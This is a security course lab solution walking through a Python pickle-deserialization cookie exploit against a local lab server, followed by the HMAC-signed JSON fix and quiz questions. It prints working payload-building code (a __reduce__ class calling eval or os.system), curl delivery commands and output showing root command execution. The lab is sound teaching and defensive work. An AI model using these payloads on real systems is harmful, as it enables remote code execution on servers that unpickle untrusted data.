# Solution — Lab 07.4 Insecure deserialization: pickle → RCE

> **Spoiler warning.** This is the complete answer. Try the hint in [LAB.md](LAB.md) first.
> **Time to follow along:** 30–45 min · **Where to run it:** any Linux/macOS shell with Python 3 (stdlib only).
> All commands are run from the lab directory unless stated otherwise:
> `modules/07-injection/labs/pickle-deserialization`
>
> Outputs below were captured in the lab container (runs as root). Your `uid=` will differ; that is not important.

---

## 1. The bug in one paragraph

`vulnerable/server.py` line 49 calls `pickle.loads(base64.urlsafe_b64decode(c["prefs"].value))` on the `prefs` cookie, which the browser fully controls. `pickle` is not a data format: it is a little stack-machine bytecode, and one of its opcodes, `REDUCE`, **calls a callable with arguments chosen by the input**. So unpickling attacker bytes is the same as running attacker code. By sending a cookie whose pickle rebuilds an object via `eval("...os.system('id')...")`, you get remote code execution as the web-server user, while the server still returns a normal-looking `200 theme=...`.

## 2. Background you need

Read [Module 07 README, §6 Insecure deserialization](../../README.md#6-insecure-deserialization).

A serializer turns an object into bytes; a deserializer turns bytes back into an object. The danger is a format that encodes **how to construct** objects — it lets the input choose which code runs during reconstruction. pickle is exactly that. The official docs say: *"The pickle module is not secure. Only unpickle data you trust."*

The mechanism, opcode by opcode:
```
\x80\x02                 PROTO 2              protocol header
c__builtin__\neval\n     GLOBAL   → push the callable builtins.eval  (any importable name!)
X....<expr>....          BINUNICODE → push the argument string
\x85                     TUPLE1   → wrap it as a 1-tuple of args
R                        REDUCE   → CALL eval(expr)          ← code runs here
.                        STOP
```
An object chooses what `REDUCE` does through its `__reduce__` method, which returns `(callable, args_tuple)`.

```
   cookie bytes (attacker)                 pickle VM (server)
   ┌───────────────────────┐    loads()    ┌──────────────────────────┐
   │ GLOBAL eval           │ ────────────► │ push eval                │
   │ BINUNICODE "<expr>"   │               │ push "<expr>"            │
   │ TUPLE1                │               │ make ("<expr>",)         │
   │ REDUCE                │               │ eval("<expr>")  ← RCE    │
   │ STOP                  │               │ returns a dict → 200 OK  │
   └───────────────────────┘               └──────────────────────────┘
```

## 3. Step-by-step walkthrough

### Step 1 — Start the server and get the legit cookie

```bash
# dir: modules/07-injection/labs/pickle-deserialization
python3 vulnerable/server.py 19074 &
echo $!
curl -si localhost:19074/login
```
Real output (trimmed):
```
HTTP/1.0 200 OK
...
Set-Cookie: prefs=gASVIQAAAAAAAAB9lCiMBXRoZW1llIwFbGlnaHSUjARsYW5nlIwCZW6UdS4=; Path=/; HttpOnly

logged in
```
Save the cookie value:
```bash
C='prefs=gASVIQAAAAAAAAB9lCiMBXRoZW1llIwFbGlnaHSUjARsYW5nlIwCZW6UdS4='
```

### Step 2 — Disassemble the legitimate cookie

A cookie is a pickle *program*. Look at it:
```bash
python3 -c "import base64,pickletools,sys; pickletools.dis(base64.urlsafe_b64decode(sys.argv[1]))" "${C#prefs=}"
```
Real output:
```
    0: \x80 PROTO      4
    2: \x95 FRAME      33
   11: }    EMPTY_DICT
   12: \x94 MEMOIZE    (as 0)
   13: (    MARK
   14: \x8c     SHORT_BINUNICODE 'theme'
   22: \x8c     SHORT_BINUNICODE 'light'
   30: \x8c     SHORT_BINUNICODE 'lang'
   37: \x8c     SHORT_BINUNICODE 'en'
   42: u        SETITEMS   (MARK at 13)
   43: .    STOP
```
**What it means:** even the harmless cookie is a sequence of instructions: make an empty dict, push four strings, `SETITEMS` to fill the dict, `STOP`. The unpickler is a VM. Nothing stops a cookie from using the `GLOBAL`/`REDUCE` opcodes instead of `SETITEMS`.

Confirm normal behaviour:
```bash
curl -s localhost:19074/prefs -H "Cookie: $C"; echo
```
```
theme=light
```

### Step 3 — Build a malicious cookie with `__reduce__`

Write a tiny class whose `__reduce__` tells pickle to call `eval` on an expression. The expression runs a command and then returns a normal dict so the server's `prefs.get('theme')` still works and the response looks fine.

```bash
cat > /tmp/evil.py <<'EOF'
import base64, pickle
class Evil:
    def __reduce__(self):
        return (eval, ("__import__('os').system('id > /tmp/pickle-proof') or {'theme':'pwned'}",))
print("prefs=" + base64.urlsafe_b64encode(pickle.dumps(Evil())).decode())
EOF
rm -f /tmp/pickle-proof
EV=$(python3 /tmp/evil.py)
echo "$EV"
```
Example output (yours will match):
```
prefs=gASVYgAAAAAAAACMCGJ1aWx0aW5zlIwEZXZhbJSTlIxGX19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ2lkID4gL3RtcC9waWNrbGUtcHJvb2YnKSBvciB7J3RoZW1lJzoncHduZWQnfZSFlFKULg==
```

### Step 4 — Fire it

```bash
curl -s localhost:19074/prefs -H "Cookie: $EV"; echo
cat /tmp/pickle-proof
```
Real output:
```
theme=pwned
uid=0(root) gid=0(root) groups=0(root)
```
**What it means:** the server ran `id` for us and wrote it to `/tmp/pickle-proof`. The HTTP response is a normal `theme=pwned`. The `eval(... or {...})` trick means the expression *evaluates to a dict*, so `prefs.get('theme')` succeeds and the server answers 200. This is the quiet-RCE pattern from LAB.md Step 3.

### Step 5 — Why `os.system` directly is noisier (LAB.md Hint)

```bash
cat > /tmp/evil2.py <<'EOF'
import base64, pickle, os
class Evil:
    def __reduce__(self):
        return (os.system, ("id > /tmp/pickle-proof2",))
print("prefs=" + base64.urlsafe_b64encode(pickle.dumps(Evil())).decode())
EOF
EV2=$(python3 /tmp/evil2.py)
curl -s localhost:19074/prefs -H "Cookie: $EV2"; echo
cat /tmp/pickle-proof2
```
```
bad prefs: AttributeError
uid=0(root) gid=0(root) groups=0(root)
```
**What it means:** the command *still ran* (the marker file has the output), but `os.system` returns an int `0`, so `prefs.get('theme')` raises `AttributeError` and the server replies `400 bad prefs`. RCE either way, but the `eval(... or {dict})` form keeps the response looking normal, which matters to an attacker avoiding alarms.

Disassemble this one to see `GLOBAL posix system` + `REDUCE`:
```bash
python3 -c "import base64,pickletools,sys; pickletools.dis(base64.urlsafe_b64decode(sys.argv[1]))" "${EV2#prefs=}"
```
```
   11: \x8c SHORT_BINUNICODE 'posix'
   19: \x8c SHORT_BINUNICODE 'system'
   28: \x93 STACK_GLOBAL
   30: \x8c SHORT_BINUNICODE 'id > /tmp/pickle-proof2'
   56: \x85 TUPLE1
   58: R    REDUCE
   60: .    STOP
```

### Step 6 — Run the exploit script, then stop the server

```bash
python3 exploit/exploit.py 19074; echo "exit code: $?"
```
Real output (trimmed):
```
[*] payload disassembly (GLOBAL pushes eval, REDUCE calls it):
    0: \x80 PROTO      2
    2: c    GLOBAL     '__builtin__ eval'
   22: X    BINUNICODE "__import__('os').system('id > /tmp/pickle-lab-XXXX/pwned') or {'theme': 'pwned', 'lang': 'en'}"
  127: \x85 TUPLE1
  130: R    REDUCE
  133: .    STOP
[*] server answered 200: theme=pwned
[+] marker written by the server: uid=0(root) gid=0(root) groups=0(root)
EXPLOIT SUCCEEDED
exit code: 0
```
```bash
kill %1
rm -f /tmp/pickle-proof /tmp/pickle-proof2
```

### Step 7 — The same cookie against the patched server

```bash
python3 patched/server.py 19074 &
curl -si localhost:19074/login
```
```
HTTP/1.0 200 OK
...
Set-Cookie: prefs=eyJsYW5nIjoiZW4iLCJ0aGVtZSI6ImxpZ2h0In0.ytZD3ED_suEibBPeo1uWcV_RB7-eKDum9YkwvaJHRII; Path=/; HttpOnly; Secure; SameSite=Lax

logged in
```
The cookie is now `base64(JSON).base64(HMAC)`. The part before the dot base64-decodes to plain JSON:
```bash
python3 -c "import base64; print(base64.urlsafe_b64decode('eyJsYW5nIjoiZW4iLCJ0aGVtZSI6ImxpZ2h0In0'+'='))"
# b'{"lang":"en","theme":"light"}'
```
Send the malicious pickle cookie now:
```bash
EV=$(python3 /tmp/evil.py); rm -f /tmp/pickle-proof
curl -s localhost:19074/prefs -H "Cookie: $EV"; echo
ls /tmp/pickle-proof 2>&1
```
```
bad prefs
ls: cannot access '/tmp/pickle-proof': No such file or directory
```
No file written: the bytes were never unpickled (never even parsed). Tampering with a valid cookie fails the same way:
```bash
# flip "light" -> "dark" in the JSON but keep the old signature
T=$(python3 -c "import base64;print(base64.urlsafe_b64encode(b'{\"lang\":\"en\",\"theme\":\"dark\"}').decode().rstrip('='))")
SIG=ytZD3ED_suEibBPeo1uWcV_RB7-eKDum9YkwvaJHRII
curl -s localhost:19074/prefs -H "Cookie: prefs=$T.$SIG"; echo
```
```
bad prefs
```
`kill %1` when done.

## 4. The exploit, explained line by line

```python
class Evil:
    def __init__(self, marker):
        self.marker = marker
    def __reduce__(self):
        expr = (f"__import__('os').system('id > {self.marker}') or "
                f"{{'theme': 'pwned', 'lang': 'en'}}")
        return (eval, (expr,))
```
`__reduce__` is pickle's hook: *"to reconstruct me, call this callable with these args."* Returning `(eval, (expr,))` makes the unpickler run `eval(expr)`.
- `__import__('os').system('id > marker')` runs the command; `os` wasn't imported in the attacker's namespace, so `__import__` fetches it at runtime.
- `... or {'theme': 'pwned', ...}` — `system` returns `0` (falsy), so the whole expression evaluates to the dict. The server's `prefs.get('theme')` then works and returns 200.

```python
payload = pickle.dumps(Evil(marker), protocol=2)
pickletools.dis(payload, out=sys.stdout, annotate=0)
```
Serialises the object and prints its opcodes so you can see `GLOBAL eval` and `REDUCE`.

```python
cookie = "prefs=" + base64.urlsafe_b64encode(payload).decode()
st, _, body = get(port, "/prefs", cookie)
if os.path.exists(marker):
    ... "EXPLOIT SUCCEEDED"
```
Proof of execution is a **marker file written by the server**, not the HTTP body. That's robust: it works even when the response is suppressed, which is how you confirm *blind* deserialization RCE in the real world. The marker lives in a fresh `tempfile.mkdtemp()` dir, so runs don't collide.

The `--legit` mode just checks `/login` then `/prefs` returns `theme=light`, so a fix that broke normal prefs would be caught.

## 5. The fix, explained

The patch changes the **format** and adds **integrity** and a **schema**. Key diff:

```diff
-import pickle
+import hashlib, hmac, json, os
 ...
+KEY = os.environ.get("PREFS_KEY", "").encode() or os.urandom(32)   # from a secret manager in prod
 DEFAULTS = {"theme": "light", "lang": "en"}
+ALLOWED = {"theme": {"light", "dark"}, "lang": {"en", "de", "fr"}}
+
+def sign(obj):
+    raw = json.dumps(obj, separators=(",", ":"), sort_keys=True).encode()
+    return b64e(raw) + "." + b64e(hmac.new(KEY, raw, hashlib.sha256).digest())
+
+def verify(token):
+    try:
+        data_b64, sig_b64 = token.split(".", 1)
+        raw = b64d(data_b64)
+        if not hmac.compare_digest(b64d(sig_b64), hmac.new(KEY, raw, hashlib.sha256).digest()):
+            return None
+        obj = json.loads(raw)
+    except (ValueError, TypeError):
+        return None
+    if not isinstance(obj, dict):
+        return None
+    return {k: v for k, v in obj.items() if k in ALLOWED and v in ALLOWED[k]}
 ...
-            prefs = pickle.loads(base64.urlsafe_b64decode(c["prefs"].value))   # BUG: RCE
-            return self.send(200, f"theme={prefs.get('theme')}")
+            prefs = verify(c["prefs"].value) if "prefs" in c else None
+            if prefs is None:
+                return self.send(400, "bad prefs")
+            return self.send(200, f"theme={prefs.get('theme', 'light')}")
```

| Change | Why it closes the hole |
|---|---|
| **JSON instead of pickle** | JSON's grammar can only produce dict/list/str/int/float/bool/None. There is no opcode to import or call anything, so parsing attacker JSON cannot execute code. This alone stops the RCE. |
| **HMAC-SHA256 signature, verified before parsing** | The server only parses blobs it issued. `hmac.compare_digest` is constant-time (no signature-timing oracle). Even JSON parser quirks or value tampering (changing `theme` to something a later template chokes on) are shut out. |
| **Verify, THEN parse** | Order matters: an unsigned/forged blob is rejected before `json.loads` ever touches it. |
| **Schema allowlist** (`ALLOWED`) | Only known keys with known values survive. A signed-but-weird value can't slip through. |
| Key from env/secret manager; `Secure; SameSite=Lax` on the cookie | Operational hardening. |

**What it still does NOT cover:**
- **Signing a dangerous format is not a fix.** If you HMAC a *pickle* and the key leaks, you're back to RCE. This happened repeatedly with leaked Django `SECRET_KEY`s and `PickleSerializer` sessions. The fix is the data-only format first; the signature is defence in depth.
- **JSON libraries with polymorphic typing** (Jackson/fastjson `@class`, Json.NET `TypeNameHandling.All`) re-introduce gadget instantiation. Python's stdlib `json` has none, so we're safe here.
- **A "restricted unpickler"** (`find_class` allowlist) is weaker than switching formats: allowlists of "safe" classes have been bypassed many times. Treat `pickle`, `marshal`, `shelve`, `joblib`, `dill`, `pandas.read_pickle`, `numpy.load(allow_pickle=True)`, `torch.load(weights_only=False)` and `yaml.load` (unsafe loader) as code execution, period.
- **Business-logic meaning** of the values still needs validating (the schema does that here).

## 6. Verify

```bash
# dir: modules/07-injection/labs/pickle-deserialization   (stop any server on 19074 first)
bash test.sh; echo "exit code: $?"
```
Real output (trimmed):
```
== exploit vs vulnerable ==
[*] payload disassembly (GLOBAL pushes eval, REDUCE calls it):
    ...
    2: c    GLOBAL     '__builtin__ eval'
  130: R    REDUCE
[*] server answered 200: theme=pwned
[+] marker written by the server: uid=0(root) gid=0(root) groups=0(root)
EXPLOIT SUCCEEDED
== exploit vs patched ==
    ...
[*] server answered 400: bad prefs
EXPLOIT FAILED
== functional check vs patched ==
legit prefs -> 200 theme=light
PASS: exploit succeeds on vulnerable, fails on patched
exit code: 0
```

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| Your malicious cookie returns `400 bad prefs` on the vulnerable server | base64 got mangled (padding/url-safe) or the class raised before returning | Use `base64.urlsafe_b64encode`; have `__reduce__` return `(eval, (expr,))` where `expr` ends in a dict |
| The response is 400 but RCE still happened | You used `(os.system, (...))`; it returns an int, so `prefs.get` fails | Expected. Use `eval(... or {dict})` for a clean 200, or just check your marker file |
| `__reduce__` runs on *your* machine, not the server | You called `pickle.loads` locally | Only `dumps` locally; the server does the `loads` |
| Marker file never appears | Wrong path, or server runs as a user who can't write there | Use a path under `/tmp` and a fresh name each run |
| Patched server returns 400 for the normal cookie | You changed `KEY` between login and prefs (e.g. restarted with `os.urandom`) | Keep the same process, or set `PREFS_KEY` in the env |
| `Address already in use` | Old server still on 19074 | `kill %1` or `pkill -f "server.py 19074"` |

## 8. Check your understanding

1. Why is calling `pickle.loads()` on a cookie fundamentally different from `json.loads()`?
   <details><summary>Answer</summary>pickle is a stack-machine bytecode with opcodes (<code>GLOBAL</code>, <code>REDUCE</code>) that import and call arbitrary callables with input-chosen arguments. JSON's grammar produces only inert data (dict/list/str/number/bool/null); there is no construct that runs code.</details>

2. What does `__reduce__` return, and how does the unpickler use it?
   <details><summary>Answer</summary>It returns a tuple <code>(callable, args)</code> (optionally more). The unpickler, at the <code>REDUCE</code> opcode, calls <code>callable(*args)</code> to "reconstruct" the object. An attacker sets callable to <code>eval</code> or <code>os.system</code>.</details>

3. The exploit writes a marker file instead of reading the HTTP body. Why is that a better proof?
   <details><summary>Answer</summary>It proves code executed server-side even when the response is empty, errors, or is not reflected back — i.e. it works for blind deserialization, the common real-world case.</details>

4. Is adding an HMAC to the pickle cookie a sufficient fix? Why or why not?
   <details><summary>Answer</summary>No. If the signing key ever leaks, the attacker signs a malicious pickle and gets RCE again (this is a real, repeated incident pattern). Switch to a data-only format (JSON) first; the HMAC is an additional control, not the primary one.</details>

5. Name three other Python APIs that are equivalent to "run this data as code" and should never touch untrusted input.
   <details><summary>Answer</summary>Any three of: <code>marshal.loads</code>, <code>shelve</code>, <code>joblib.load</code>, <code>dill.loads</code>, <code>pandas.read_pickle</code>, <code>numpy.load(allow_pickle=True)</code>, <code>torch.load(weights_only=False)</code>, <code>yaml.load</code> with an unsafe loader.</details>
